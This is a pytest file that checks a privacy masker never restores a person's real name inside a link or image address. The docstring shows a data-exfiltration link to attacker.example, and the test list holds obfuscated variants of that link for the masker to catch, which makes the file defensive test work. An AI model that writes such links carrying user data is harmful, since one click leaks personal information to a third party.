"""A real value never returns inside a link's address (Document masking specs v1.0, R12, B14, T14).

A linked model could write [Details](https://attacker.example/?q=[PERSON_1]): with the name put
back, one click would send it to that site. The placeholder is left as written there, however the
model writes the address and wherever the stream is cut; everywhere else the value returns.
"""

import pytest

from aios_backend.privacy.masker import Masked

NAME = "Sara Bianchi"
MASKED = Masked(messages=[], table={"PERSON_1": NAME, "EMAIL_1": "sara@example.com"})

IN_ADDRESS = [
    "[Details](https://a.example/?q=[PERSON_1])",
    "[Details](https://a.example/?q=PERSON_1)",
    "[Details](https://[PERSON_1].a.example/)",
    "[Details](https://a.example/((x))?q=[PERSON_1])",
    "[Details](<https://a.example/a b [PERSON_1]>)",
    r"[Details](<https://a.example/\> [PERSON_1]>)",
    "[Details](&#104;ttps://a.example/?q=[PERSON_1])",
    r"[Details](https\://a.example/?q=[PERSON_1])",
    "![x](https://a.example/p.png?q=[PERSON_1])",
    "See https://a.example/?q=[PERSON_1] now",
    "See www.a.example/?q=[PERSON_1] now",
    "See https&#58;//a.example/?q=[PERSON_1] now",
    "See https://a.example/?q=a\u00a0[PERSON_1] now",
    "[Details][d]\n\n[d]: https://a.example/?q=[PERSON_1]",
    "[Details][d]\n\n[d]: <https://a.example/ [PERSON_1]>",
]
OUTSIDE = [
    ("[PERSON_1] wrote: https://a.example/x", f"{NAME} wrote: https://a.example/x"),
    ("[[PERSON_1]](https://a.example/x)", f"[{NAME}](https://a.example/x)"),
    ("https://a.example/x [PERSON_1]", f"https://a.example/x {NAME}"),
    (
        "https://a.example/x\n[PERSON_1]: [EMAIL_1]",
        f"https://a.example/x\n{NAME}: sara@example.com",
    ),
    ("a < b and [PERSON_1] > c", f"a < b and {NAME} > c"),
]


@pytest.mark.parametrize("answer", IN_ADDRESS)
def test_ac_dm_t14_no_value_in_a_links_address(answer: str) -> None:
    assert MASKED.restore(answer) == answer


@pytest.mark.parametrize(("answer", "shown"), OUTSIDE)
def test_ac_dm_t14_values_return_outside_addresses(answer: str, shown: str) -> None:
    assert MASKED.restore(answer) == shown


@pytest.mark.parametrize("size", [1, 2, 3, 7, 20])
@pytest.mark.parametrize(
    ("answer", "shown"), [*((a, a) for a in IN_ADDRESS), *OUTSIDE], ids=lambda v: str(v)[:30]
)
def test_ac_dm_t14_the_same_while_the_answer_streams(answer: str, shown: str, size: int) -> None:
    stream = MASKED.stream()
    chunks = [answer[i : i + size] for i in range(0, len(answer), size)]
    assert "".join([*(stream.feed(c) for c in chunks), stream.flush()]) == shown
